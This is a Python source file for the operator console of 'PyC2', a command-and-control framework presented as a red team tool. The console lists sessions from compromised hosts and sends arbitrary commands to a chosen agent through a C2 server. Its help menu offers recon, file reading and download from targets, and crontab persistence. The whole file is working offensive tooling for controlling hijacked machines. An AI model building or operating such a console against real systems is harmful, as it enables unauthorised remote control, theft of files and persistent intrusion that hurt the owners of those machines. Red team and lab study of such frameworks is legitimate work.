#!/usr/bin/env python3
"""
PyC2 Operator CLI — Interactive Red Team Console
"""

import requests
import time
import sys
from colorama import Fore, Style, init

init(autoreset=True)

C2_SERVER = "http://127.0.0.1:8080"

def banner():
    print(f"""{Fore.RED}
  ╔══════════════════════════════════════╗
  ║   PyC2 Operator Console             ║
  ║   Red Team C2 Framework             ║
  ║   Author: Tejas Lokare              ║
  ╚══════════════════════════════════════╝
{Style.RESET_ALL}""")

def list_sessions():
    try:
        r = requests.get(f"{C2_SERVER}/sessions")
        sessions = r.json()
        if not sessions:
            print(f"{Fore.YELLOW}[!] No active sessions{Style.RESET_ALL}")
            return []
        print(f"\n{Fore.GREEN}{'─'*70}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}  {'ID':<14} {'Hostname':<18} {'User':<14} "
              f"{'OS':<20} {'Last Seen'}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}{'─'*70}{Style.RESET_ALL}")
        for i, s in enumerate(sessions):
            print(f"  {Fore.YELLOW}[{i}]{Style.RESET_ALL} "
                  f"{s['agent_id']:<12} "
                  f"{s['hostname']:<18} "
                  f"{s['username']:<14} "
                  f"{s['os'][:18]:<20} "
                  f"{s['last_seen']}")
        print(f"{Fore.GREEN}{'─'*70}{Style.RESET_ALL}\n")
        return sessions
    except Exception as e:
        print(f"{Fore.RED}[-] Cannot reach C2 server: {e}{Style.RESET_ALL}")
        return []

def interact(agent_id):
    print(f"\n{Fore.GREEN}[+] Interacting with agent: "
          f"{Fore.YELLOW}{agent_id}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}Type commands to execute on target. "
          f"Type 'back' to return to main menu.{Style.RESET_ALL}\n")

    while True:
        try:
            cmd = input(f"{Fore.RED}PyC2({agent_id[:8]}) >{Style.RESET_ALL} ").strip()

            if not cmd:
                continue
            if cmd.lower() == "back":
                break
            if cmd.lower() == "help":
                print(f"""
{Fore.CYAN}{'─'*55}
  BUILT-IN COMMANDS
{'─'*55}{Style.RESET_ALL}
  whoami           current user
  pwd              current directory
  cd <path>        change directory
  ls               list files
  uname -a         kernel info
  back             return to main menu

{Fore.YELLOW}{'─'*55}
  RECON MODULE
{'─'*55}{Style.RESET_ALL}
  recon.sysinfo    full system information
  recon.network    network interfaces & IPs
  recon.processes  running processes
  recon.ports      open ports (ss -tlnp)
  recon.connections active network connections
  recon.users      local system users
  recon.sudo       sudo privileges
  recon.ping <subnet>  ping sweep e.g. recon.ping 192.168.56

{Fore.GREEN}{'─'*55}
  FILE MODULE
{'─'*55}{Style.RESET_ALL}
  file.ls <path>           list directory
  file.read <path>         read text file
  file.download <path>     download file (base64)
  file.search <dir> <kw>   search files by keyword

{Fore.RED}{'─'*55}
  PERSISTENCE MODULE  (lab only — always clean up)
{'─'*55}{Style.RESET_ALL}
  persist.install  add crontab persistence
  persist.check    check if persistence active
  persist.remove   remove persistence (clean up)
{Fore.CYAN}{'─'*55}{Style.RESET_ALL}
""")
                continue

            # Send command
            r = requests.post(f"{C2_SERVER}/send_command", json={
                "agent_id": agent_id,
                "command":  cmd
            })
            data   = r.json()
            cmd_id = data.get("cmd_id")

            if not cmd_id:
                print(f"{Fore.RED}[-] Failed to queue command{Style.RESET_ALL}")
                continue

            # Poll for result
            print(f"{Fore.CYAN}[*] Waiting for result...{Style.RESET_ALL}")
            for _ in range(30):
                time.sleep(1)
                res = requests.get(f"{C2_SERVER}/get_result/{cmd_id}").json()
                if res.get("status") != "pending":
                    output = res.get("output", "(no output)")
                    print(f"\n{Fore.GREEN}[OUTPUT]:{Style.RESET_ALL}")
                    print(f"{output}\n")
                    break
            else:
                print(f"{Fore.YELLOW}[!] Timeout waiting for result{Style.RESET_ALL}")

        except KeyboardInterrupt:
            print("\n[*] Use 'back' to exit session")

def main():
    banner()
    while True:
        print(f"\n{Fore.CYAN}Main Menu:{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}[1]{Style.RESET_ALL} List Sessions")
        print(f"  {Fore.YELLOW}[2]{Style.RESET_ALL} Interact with Agent")
        print(f"  {Fore.YELLOW}[3]{Style.RESET_ALL} View Logs")
        print(f"  {Fore.YELLOW}[0]{Style.RESET_ALL} Exit\n")

        choice = input(f"{Fore.RED}PyC2 >{Style.RESET_ALL} ").strip()

        if choice == "1":
            list_sessions()

        elif choice == "2":
            sessions = list_sessions()
            if sessions:
                idx = input("Select session number: ").strip()
                try:
                    agent = sessions[int(idx)]
                    interact(agent["agent_id"])
                except (ValueError, IndexError):
                    print(f"{Fore.RED}[-] Invalid selection{Style.RESET_ALL}")

        elif choice == "3":
            try:
                r = requests.get(f"{C2_SERVER}/logs")
                print(f"\n{r.json().get('logs', 'No logs yet')}")
            except Exception as e:
                print(f"{Fore.RED}[-] Error: {e}{Style.RESET_ALL}")

        elif choice == "0":
            print(f"{Fore.YELLOW}[*] Exiting operator console{Style.RESET_ALL}")
            sys.exit(0)

if __name__ == "__main__":
    main()
